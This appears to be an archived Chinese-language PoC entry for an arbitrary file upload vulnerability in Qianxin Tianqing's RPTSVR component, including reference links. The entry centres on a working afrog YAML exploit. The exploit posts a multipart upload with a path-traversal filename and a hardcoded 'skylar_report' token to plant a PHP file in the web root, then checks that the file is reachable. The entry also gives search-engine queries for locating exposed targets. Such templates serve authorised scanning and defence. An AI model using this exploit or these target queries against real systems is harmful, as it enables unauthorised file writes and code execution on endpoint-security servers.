---
title: 'qianxin-tianqing-rptsvr-fileupload: 奇安信天擎 RPTSVR 文件上传漏洞'
cve: ''
severity: 高危
type: ''
vendor: 奇安信
product: 奇安信天擎RPTSVR
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/qianxin-tianqing-rptsvr-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/Vaot5RJTuRT0-3cuH6ZAZAz-o4Fyu8Rjsd_MNmTm5JOagK38gsh8cYu5ngt8jCnkzOk-egs4cVgOAWEzPOnjNQZFSTYdmr7RRjVMqlm66ZrNkR6DjdE4RRsVZ_jE_fXISLD8XCaaxmE
references:
- https://mcp.csdn.net/6915465e5511483559e9cece.html
- https://github.com/AboSteam/POPC/blob/main/%E5%A5%87%E5%AE%89%E4%BF%A1%E5%A4%A9%E6%93%8Erptsvr%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0.md
- https://blog.csdn.net/qq_36618918/article/details/135652094
- https://cn-sec.com/archives/2421288.html
- https://blog.csdn.net/pink/article/details/155041928
- https://blog.csdn.net/weixin_43567873/article/details/137382300
- https://www.vulncheck.com/advisories/qianxin-tianqing-management-center-arbitrary-file-upload
- https://nvd.nist.gov/vuln/detail/CVE-2024-13984
- https://cvefeed.io/vuln/detail/CVE-2024-13984
- https://github.com/advisories/GHSA-5g4f-pj2h-5mvx
---

# qianxin-tianqing-rptsvr-fileupload: 奇安信天擎 RPTSVR 文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Vaot5RJTuRT0-3cuH6ZAZAz-o4Fyu8Rjsd_MNmTm5JOagK38gsh8cYu5ngt8jCnkzOk-egs4cVgOAWEzPOnjNQZFSTYdmr7RRjVMqlm66ZrNkR6DjdE4RRsVZ_jE_fXISLD8XCaaxmE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：奇安信天擎RPTSVR
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

hunter: web.title=="360新天擎" || web.title=="360天擎终端安全管理系统"fofa: "奇安信天擎"

## PoC

```yaml
id: qianxin-tianqing-rptsvr-fileupload

info:
  name: 奇安信天擎 RPTSVR 文件上传漏洞
  author: zan8in
  severity: critical
  verified: true
  description: |-
    hunter: web.title=="360新天擎" || web.title=="360天擎终端安全管理系统"
    fofa: "奇安信天擎"
  reference:
    - https://mp.weixin.qq.com/s/CkvAaxQThv_33e_CG9Md5w
  tags: qianxin,tianqing,fileupload
  created: 2024/02/29

set:
  randstr: randomLowercase(20)
  randbody: randomLowercase(32)
  rboundary: randomLowercase(8)
rules:
  r0:
    request:
      method: POST
      path: /rptsvr/upload
      headers:
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary{{rboundary}}
      body: "\
        ------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"uploadfile\";filename=\"../../../application/api/controllers/{{randstr}}.php\"\r\n\
        Content-Type: text/x-python\r\n\
        \r\n\
        {{randbody}}\r\n\
        ------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"token\"\r\n\
        \r\n\
        skylar_report\r\n\
        ------WebKitFormBoundary{{rboundary}}--\r\n\
        "
    expression: response.status == 200
  r1:
    request:
      method: GET
      path: /application/api/controllers/{{randstr}}.php
    expression: response.status == 200 && response.body.bcontains(bytes(randbody))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_qianxin-tianqing-rptsvr-fileupload-奇安信天擎-rptsvr-文件上传漏洞.yaml`](../../pocs/2025/2025_qianxin-tianqing-rptsvr-fileupload-奇安信天擎-rptsvr-文件上传漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/qianxin-tianqing-rptsvr-fileupload.yaml
- https://mcp.csdn.net/6915465e5511483559e9cece.html
- https://github.com/AboSteam/POPC/blob/main/%E5%A5%87%E5%AE%89%E4%BF%A1%E5%A4%A9%E6%93%8Erptsvr%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0.md
- https://blog.csdn.net/qq_36618918/article/details/135652094
- https://cn-sec.com/archives/2421288.html
- https://blog.csdn.net/pink/article/details/155041928
- https://blog.csdn.net/weixin_43567873/article/details/137382300
- https://www.vulncheck.com/advisories/qianxin-tianqing-management-center-arbitrary-file-upload
- https://nvd.nist.gov/vuln/detail/CVE-2024-13984
- https://cvefeed.io/vuln/detail/CVE-2024-13984
- https://github.com/advisories/GHSA-5g4f-pj2h-5mvx
